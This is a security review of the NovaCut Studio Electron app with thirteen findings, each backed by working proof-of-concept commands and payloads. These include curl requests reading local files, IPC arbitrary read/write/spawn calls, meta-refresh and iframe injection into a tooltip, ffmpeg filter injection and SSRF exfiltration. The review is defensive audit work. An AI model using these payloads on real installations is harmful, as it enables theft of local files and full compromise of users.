# NovaCut Studio — Electron security review (attack surface & packaging)

Scope: `main.js`, `preload.js`, `renderer/index.html`, `renderer/js/*`, `cli/cli.mjs`, `package.json` build config, `dist/`.
Method: live GUI driven over CDP (Electron 45.x, port 9334) + headless `--cli` runs against crafted projects + raw HTTP against the app's own server + asar inspection.
Evidence artifacts: `review/artifacts/security/` (JSON results, probe logs, rendered frames, malicious `.ncproj` files, asar extracts).
Environment caveats: the harness shell inherits `ELECTRON_RUN_AS_NODE=1` and this GPU-less VM needs `--no-sandbox --disable-gpu --in-process-gpu` to boot Electron; those are **harness** flags, so no product-sandbox claim is derived from the live run (`sandbox:false` is assessed statically). The GUI never calls `app.disableHardwareAcceleration()` (only `--cli` does, main.js:18), so it aborts on GPU-less hosts ("GPU process isn't usable") — environment-dependent robustness only.

Severity summary

| ID | Sev | Title | Verified |
|----|-----|-------|----------|
| F1 | High | `/__media/` = unauthenticated arbitrary file read for any local process/webpage | execution |
| F2 | Critical | IPC surface = arbitrary read/write/spawn, no sender or origin validation | execution |
| F3 | Critical | Project-controlled tooltip `innerHTML` → CSP bypass → `window.api` on attacker origin | execution |
| F4 | High | ffmpeg filter-graph injection from project JSON → local file exfiltration into video | execution |
| F5 | Medium | ffmpeg SSRF: `media.path` accepts remote protocols, bypasses CSP `connect-src` | execution |
| F6 | Medium | `media:thumb` arbitrary outPath/recursive mkdir; `record:save` ext path traversal | execution |
| F7 | Medium | No project schema validation → crashes/DoS + injection surface | execution |
| F8 | Medium | Production debug hooks: `window.__novacut`, unauthenticated `NC_DEBUG_PORT` CDP, path/error logs | execution |
| F9 | Low | Static-server prefix-match guard bypass (sibling `renderer*` dir) | execution |
| F10 | Low | Double `decodeURIComponent` in `/__media/` (latent bug, no extra privilege) | execution |
| F11 | Low | CSP gaps: no base-uri/object-src/form-action/frame-ancestors; meta-only; navigation unguarded | execution |
| F12 | Low | `sandbox:false` renderer; `--cli` appends `--no-sandbox` | static |
| F13 | Low | Packaging: artifacts current, but renderer source ships loose and is dynamic-imported by main | execution |

---

## F1 — High — `/__media/` serves any absolute path, with no auth, Host, Origin or token check
`main.js:118-119` (branch), `main.js:152` (loopback bind). Verified by execution.

PoC (port 59687 discovered from `location.origin` / `Get-NetTCPConnection -OwningProcess`):
```
curl.exe -s -o NUL -w "%{http_code} %{size_download}\n" "http://127.0.0.1:59687/__media/C:/Windows/win.ini"
curl.exe -s -o NUL -w "%{http_code} %{size_download}\n" "http://127.0.0.1:59687/__media/C:/Users/MY/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt"
curl.exe -s -D - -o NUL -H "Host: attacker.example" -H "Origin: http://attacker.example" "http://127.0.0.1:59687/__media/C:/Windows/win.ini"
```
Observed: `200 92`, `200 24079` (history content began `cd C:\Users\MY\.lmstudio\models\...`), `.gitconfig` `200 76`;
response headers `HTTP/1.1 200 OK / Content-Type: application/octet-stream / Accept-Ranges: bytes` with **no** `Access-Control-Allow-Origin`, no auth challenge, no Host validation — spoofed Host/Origin still 200. Response body of win.ini: `; for 16-bit app support / [fonts] / [extensions]`.
Exploitability: read-only, but any process of any user on the machine can read every file the app user can read (SSH keys, browser cookie DBs, `.env`, source). A malicious web page reaches it via DNS rebinding once it guesses the random port (scan of loopback ranges; the port is also exposed to the renderer via `location.origin`). Not rated Critical alone because it is loopback-only and read-only.

## F2 — Critical — preload exposes arbitrary read/write/spawn IPC; main never validates sender, origin or path
`preload.js:3-27`; handlers `main.js:279-280` (`project:read/write`), `254-259` (`media:thumb`), `297-334` (`export:start`), `344-350` (`record:save`). Every handler ignores `_e` (no `senderFrame`/URL check) and none has a path allow-list. Verified by execution from the live page (`review/artifacts/security/expr-ipc.js`):
```
readProject('C:\\Windows\\win.ini')            -> "; for 16-bit app support\r\n[fonts]..."
readProject('C:\\Users\\MY\\.gitconfig')        -> "[user]\n\tname = Mark Yang\n..."
writeProject(<review path>/ipc-write-proof.txt) -> true   (file: "IPC-ARBITRARY-WRITE-OK")
thumb(still.png, 0, <review path>/deep/a/b/c/thumb-nested.jpg) -> true (dirs created recursively)
startExport(['-version'], 1)                    -> {code:0}                     (arbitrary argv)
startExport(['-f','lavfi','-i','testsrc=s=64x64:d=1','-y',<review path>/ffmpeg-argv-write.mp4],1) -> {code:0}, 3281-byte mp4 written
saveRecording([80,87,78], 'x/../../escaped.bin') -> "...\\udata\\escaped.bin"  (escaped recordings dir, 3 bytes)
```
Also proven **from a foreign origin** (`http://127.0.0.1:8899`) after navigation: `hasApi=object, keys=16`, `readProject` returned win.ini, `writeProject` wrote `foreign-origin-write.txt`. `project:write` = attacker-controlled bytes at an attacker-chosen path (startup-folder persistence / arbitrary file corruption). Precondition: any script execution in the page (F3) or navigation (F3b); no user dialog is required for any of these calls.

## F3 — Critical — tooltip `innerHTML` sink turns a malicious project into code execution / full IPC
Sink: `renderer/js/timeline.js:34-35` (`tooltip.innerHTML = html`), sources `timeline.js:618` (`c.transition.type`) and `timeline.js:628` (`media.name`) — both come straight from the `.ncproj` JSON. Verified by execution (crafted project → `deserialize` → real `pointermove` over the clip → real tooltip):
```
tooltip_html = "<b><iframe src="/__media/C:/.../payload.html" width="8" height="8"></iframe>REAL-SINK-CLEAN</b><br>..."
iframe_in_tooltip=true  iframe_script_ran="string"  parent_api_keys=16  parent_readProject=true
```
(a) Same-origin iframe: `default-src 'self'` allows `/__media/<any local .html>`, and those responses carry **no CSP header**, so the framed document runs JS in the app origin and reaches `window.parent.api` → F2. Prereq: one attacker-supplied HTML/JS file on disk (bundled with the project).
(b) Pure markup, no second file, no script — verified:
```
tooltip_has_meta=true ; target URL became http://127.0.0.1:8899/probe.html?via=metarefresh
probe page self-report: api=object&novacut=undefined&origin=http%3A%2F%2F127.0.0.1%3A8899&topApi=object
```
`<meta http-equiv="refresh">` inserted via `innerHTML` navigates the top window; `main.js` has **no `will-navigate` guard**, so the preload re-runs and `window.api` survives on the attacker origin (probe page then read win.ini and wrote a file, see F2). Blocked vectors (verified): inline `onerror`, inline `<script>`, `javascript:` URL, cross-origin iframe (`frame-src blocked=http://127.0.0.1:8899`), CSS `url()` exfil (`img-src` blocked). `window.open` child did **not** inherit preload (`api=undefined`) — not a vector. Preconditions: user opens a crafted `.ncproj` (open dialog offers "All Files"; `project:read` has no extension/validation check) and hovers a clip.

## F4 — High — ffmpeg filter-graph injection via unvalidated project fields → local file exfiltration
`renderer/js/exporter.js:90` (`fontsize=${size}:fontcolor=${color}`), `164` (`xfade=transition=${type}`), `251-253` (`fontsize=${st.size}:fontcolor=${st.color}`); `util.js:35-44` escapes only the *title text*, never size/color/type. Verified by execution (`cli/cli.mjs frame`, project `evil-title-color.ncproj`):
```
title.color = "white,drawtext=textfile='C\\:/Windows/win.ini':fontsize=44:x=40:y=80"
node cli/cli.mjs frame --project review/artifacts/security/evil-title-color.ncproj --at 0 --out review/artifacts/security/inject-frame.png
-> {"ok":true,...,"png":"review/artifacts/security/inject-frame.png"}
```
`inject-frame.png` visibly renders win.ini's first lines (`; for 16-bit app support`, `[fonts]`) inside the exported frame. Control with a nonexistent textfile exits 3 (`[AVFilterGraph] Error initializing filters`), proving the path is really opened. Also accepted: `title.size` injection, `transition.type` injection (`fade:duration=0.5,drawtext=textfile=...`), `subtitleStyle.color` injection (all exit 0). Precondition: open crafted project, press Export/`frame`. This needs no renderer script at all, so it is a separate exfiltration primitive (also usable to write crafted video metadata/content).

## F5 — Medium — ffmpeg SSRF / protocol abuse from `media.path`
`exporter.js:57,59` push `media.path` straight into `-i` with no scheme allow-list; ffmpeg-static is built with `--enable-gnutls`. Verified: project with `media.path = http://127.0.0.1:8899/ffmpeg-ssrf?d=SECRET` →
```
probe-hits.log: 2026-12-08T03:57:26.110Z GET /ffmpeg-ssrf?d=SECRET host=127.0.0.1:8899
ffmpeg stderr: Error opening input file http://127.0.0.1:8899/ffmpeg-ssrf?d=SECRET
```
So a malicious project makes the app issue attacker-chosen outbound requests (exfil channel that bypasses CSP `connect-src`, which does block page `fetch`). A path starting with `-` is **not** option injection (positional after `-i`; verified error `Error opening input file -i C:\Windows\win.ini`).

## F6 — Medium — arbitrary-write amplifiers: `media:thumb` outPath and `record:save` ext
`main.js:254-259`: `fs.mkdirSync(path.dirname(outPath), {recursive:true})` then `ffmpeg ... -y outPath` with an unvalidated outPath (verified: wrote `thumb-proof.jpg`, created `deep/a/b/c/`). `main.js:344-350`: `voice-${Date.now()}.${ext}` with unvalidated `ext` → `path.join` normalises traversal (verified `udata\escaped.bin`, i.e. two levels above `recordings/`, with fully attacker-controlled bytes). Combined with F2 these are redundant, but they are separate handlers that each need their own validation.

## F7 — Medium — no project schema validation (`store.js:509-523`)
`deserialize` is `JSON.parse` + `if (!data.project) throw` + `t.clips ||= []`; every other field is trusted. Verified crashes/DoS:
```
tracks:null          -> exit 2 "state.project.tracks is not iterable"
clip.inPoint:'abc'   -> exit 2 "clip.inPoint.toFixed is not a function"
cue.start:'abc'      -> exit 2 "cue.start.toFixed is not a function"
clip.speed:'x'       -> exit 3, filtergraph "[0:v]setpts=(PTS-STARTPTS)/x,...atempo=NaN"
subtitle "it's"      -> exit 3 "[AVFilterGraph] No such filter: '0.000'"   (escapeSub's \' is wrong for ffmpeg quoting)
clip.duration:null   -> exit 2 "Timeline is empty" (handled)
```
GUI `doOpen` catches load errors with `alert` (load-only DoS), but export throws mid-build; the same missing validation is what makes F4/F5 possible.

## F8 — Medium — debug/automation hooks shipped unconditionally
`app.js:538-547` sets `window.__novacut` (state, `deserialize`, `runExport`, subtitle mutators…) with no env guard — any renderer script gets project/export control without IPC. `main.js:60-65` turns on `--remote-debugging-port` from `NC_DEBUG_PORT` with **no authentication**: verified by attaching a plain Node WebSocket client (`review/artifacts/security/cdp.mjs`) and driving `window.api` — any local process that can read/launch with that env var owns the app. `main.js:53-57` writes `userData/startup-paths.txt` (verified: `ffmpeg=C:\...\node_modules\ffmpeg-static\ffmpeg.exe`, `asar=C:\...\video-editing`) and `main.js:303,328` writes `ffmpeg-last-error.log` (verified 18 lines incl. `Input #0, data, from 'C:\Windows\win.ini'`) — predictable path/filtergraph disclosure.

## F9 — Low — prefix-match path guard bypass (`main.js:122-123`)
`filePath.startsWith(rendererDir)` is a string prefix, not a path boundary. Authorized one-shot proof (temp dir `renderer_x_probe` created at project root, then deleted):
```
GET /../main.js                     -> 403   (guard works)
GET /../package.json                -> 403
GET /../renderer_x_probe/x.txt      -> 200 "PREFIX-BYPASS-PROOF-9f3a"
GET /%2e%2e/renderer_x_probe/x.txt  -> 200
renderer_x_probe exists after cleanup: False
```
Impact limited: needs a sibling directory whose name starts with `renderer`, and `/__media/` already reads everything (F1). Fix is `path.relative`/`sep`-terminated comparison, but severity stays Low.

## F10 — Low — double `decodeURIComponent` (`main.js:116` then `119`)
Verified: `/__media/C%3A/Windows/win.ini` → 200 and `/__media/C%253A/Windows/win.ini` → 200 (only possible if decoded twice). Not independently exploitable: the `/__media/` branch has no guard at all, and the static branch decodes once (so `%252e%252e` cannot traverse it). It is a latent bug/decoding asymmetry (a real filename containing `%XX` cannot be fetched) — worth removing, not a finding on its own.

## F11 — Low — CSP and navigation gaps (`renderer/index.html:5`, `main.js` window setup)
Meta-only CSP (`default-src 'self'; media-src 'self' blob:; img-src 'self' data: blob:; style-src 'self' 'unsafe-inline'; script-src 'self'`), no `object-src`, `base-uri`, `form-action`, `frame-ancestors`; no CSP header on `/__media/` responses (verified `csp: null`). Verified effects: injected `<base href="http://127.0.0.1:8899/">` changed `document.baseURI` and hijacked relative `/__media/...` URLs (probe logged the cross-origin `payload.html` fetch); `frame-src`/`img-src` did block cross-origin framing and CSS exfil; `form-action` absent means an injected form may POST cross-origin (no auto-submit without script, so Low). No `will-navigate`/`setWindowOpenHandler` anywhere in `main.js` (grep) → navigation is unguarded (F3b). `script-src` without `unsafe-eval` should block page `eval`, but CDP-injected evaluation bypasses page CSP, so that was not measurable here.

## F12 — Low — `sandbox:false` renderer and `--cli` `--no-sandbox` (static)
`main.js:86-91`: `contextIsolation:true, nodeIntegration:false, sandbox:false` — a Chromium renderer bug becomes a full Node-process compromise without a sandbox escape. `main.js:22-23` appends `no-sandbox`/`disable-gpu-sandbox` in CLI mode (local files only, low risk). Not verified live (harness launched with `--no-sandbox`).

## F13 — Low — packaging: current, but loose renderer source is executed by the main process
Verified NOT stale: every `dist/win-unpacked/cli/core/*.js` and `cli/cli.mjs` hash equals its source; asar payload hashes equal the working tree for `main.js`, `preload.js`, all `renderer/js/*`, `cli/cli.mjs`; `package.json` differs only because electron-builder rewrites it (`1.0.0` both sides; exe ProductVersion 1.0.0.0; sources mtime ≤10:44 < build 10:48/10:52). `asarUnpack` is correct: `app.asar.unpacked/node_modules/ffmpeg-static/ffmpeg.exe` + `ffprobe-static/...` exist and are marked `unpacked:true`, `node_modules` **is** bundled inside `app.asar` (598 KB, 204 entries), so `require('ffmpeg-static')` + `unpack()` resolve. `extraFiles` correctly yields `cli/cli.mjs` and `cli/core/*` next to the exe. Defect: the full renderer JS ships as loose, user-writable files beside the exe and `main.js:42` dynamic-imports `cli/cli.mjs` in the main process — in a writable/portable install a local writer can persist code that runs as the app user (plus source disclosure).

---

## Attack chains (realistic)
1. **"Open this project" → full compromise, no second file (Critical).** Crafted `.ncproj` with `media[0].name = '<meta http-equiv="refresh" content="1;url=http://attacker/">'` → user opens project, hovers the clip → tooltip `innerHTML` → top-level navigation to attacker origin → preload still injected → attacker page calls `window.api.readProject/writeProject/startExport` (arbitrary read, arbitrary write = persistence, arbitrary process spawn). Verified end-to-end (F3b+F2).
2. **Same project + bundled `payload.html` → script in app origin (Critical).** `media.name = '<iframe src="/__media/<abs path>/payload.html">'` → framed doc has no CSP → JS runs in `http://127.0.0.1:<port>` → `window.parent.api` (16 methods). Verified (F3a).
3. **Export-only exfiltration, no renderer script (High).** Crafted project with `title.color`/`transition.type`/`subtitleStyle.color` containing `drawtext=textfile='C\:/...'` (or `media.path` = remote URL) → Export/`frame` writes local file contents into the produced video (verified visually with `win.ini`) / issues attacker-chosen HTTP requests (F4+F5).

## Defense-in-depth gaps (only what this code lacks)
- No `session.webRequest`/Host allow-list, no per-launch token, no `Origin`/`Sec-Fetch-Site` check on the loopback server; `/__media/` has no extension allow-list and no root jail.
- No `will-navigate`/`setWindowOpenHandler`/`webContents.on('will-attach-webview')` guards; preload applies to every navigation.
- No IPC sender validation (`event.senderFrame.url` vs app origin) and no path allow-list on `project:read/write`, `media:thumb`, `export:start`, `record:save`.
- No CSP response header on server responses; no `object-src 'none'`, `base-uri 'none'`, `form-action 'none'`, `frame-ancestors 'none'`.
- `window.__novacut` and `NC_DEBUG_PORT` are not gated to dev builds; debug files (`startup-paths.txt`, `ffmpeg-last-error.log`) are written unconditionally.
- No project schema validation/limits (types, ranges, string length, media-path scheme allow-list), and no validation of numeric fields before they reach `toFixed`/filter strings.

## Verification notes / cleanup
- App launched only with the verified harness command; only PID 8888 was stopped; ports 59687/9334/8899 confirmed free afterwards.
- Authorized temp dir `renderer_x_probe` created and deleted; no project source, docs, dist or tools were modified. (During asar extraction `@electron/asar extract-file` wrote copies into CWD; `main.js`, `preload.js`, `package.json` were restored byte-exact — 15665/1380/1487 bytes — and the four identical stray copies (`cli.mjs`, `exporter.js`, `store.js`, `timeline.js`) were hash-verified and removed.)
- Raw evidence: `review/artifacts/security/{ipc-result,write-result,csp-result,sink3-result,metarefresh-result,foreign-ipc-result,cli-injection*result,asar-compare-result}.json`, `probe-hits.log`, `inject-frame.png`, `asar-extract/`.

```json
{"findings":[
 {"id":"F1","severity":"High","title":"/__media/ serves any absolute path with no auth/Host/Origin check (local file read, DNS-rebinding reachable)","file":"main.js","line":118,"verified":true},
 {"id":"F2","severity":"Critical","title":"preload IPC surface gives arbitrary file read/write and arbitrary ffmpeg argv; no sender/origin/path validation","file":"preload.js","line":3,"verified":true},
 {"id":"F3","severity":"Critical","title":"project-controlled media.name/transition.type reach tooltip innerHTML; meta-refresh navigation or /__media/ iframe yields window.api on attacker origin","file":"renderer/js/timeline.js","line":35,"verified":true},
 {"id":"F4","severity":"High","title":"ffmpeg filter-graph injection via title.color/size, transition.type, subtitleStyle.color (drawtext textfile reads local files into video)","file":"renderer/js/exporter.js","line":90,"verified":true},
 {"id":"F5","severity":"Medium","title":"media.path passed to ffmpeg -i without scheme allow-list (SSRF/exfil, bypasses CSP connect-src)","file":"renderer/js/exporter.js","line":59,"verified":true},
 {"id":"F6","severity":"Medium","title":"media:thumb arbitrary outPath + recursive mkdir; record:save ext path traversal","file":"main.js","line":254,"verified":true},
 {"id":"F7","severity":"Medium","title":"No project schema validation (JSON.parse + truthiness only) -> crashes/DoS and injection surface","file":"renderer/js/store.js","line":509,"verified":true},
 {"id":"F8","severity":"Medium","title":"Unconditional window.__novacut, unauthenticated NC_DEBUG_PORT CDP, startup-paths.txt and ffmpeg-last-error.log disclosure","file":"renderer/js/app.js","line":538,"verified":true},
 {"id":"F9","severity":"Low","title":"Static-server path guard uses string prefix, sibling renderer* dir bypass","file":"main.js","line":123,"verified":true},
 {"id":"F10","severity":"Low","title":"Double decodeURIComponent in /__media/ branch (latent bug, not independently exploitable)","file":"main.js","line":119,"verified":true},
 {"id":"F11","severity":"Low","title":"CSP gaps (no base-uri/object-src/form-action/frame-ancestors, meta-only, no CSP on server responses) and no will-navigate/setWindowOpenHandler","file":"renderer/index.html","line":5,"verified":true},
 {"id":"F12","severity":"Low","title":"sandbox:false renderer; --cli appends --no-sandbox; GUI lacks disableHardwareAcceleration","file":"main.js","line":90,"verified":false},
 {"id":"F13","severity":"Low","title":"Packaging artifacts current and asarUnpack correct, but renderer source ships loose and is dynamic-imported by main (tamper/source disclosure)","file":"package.json","line":28,"verified":true}
]}
```
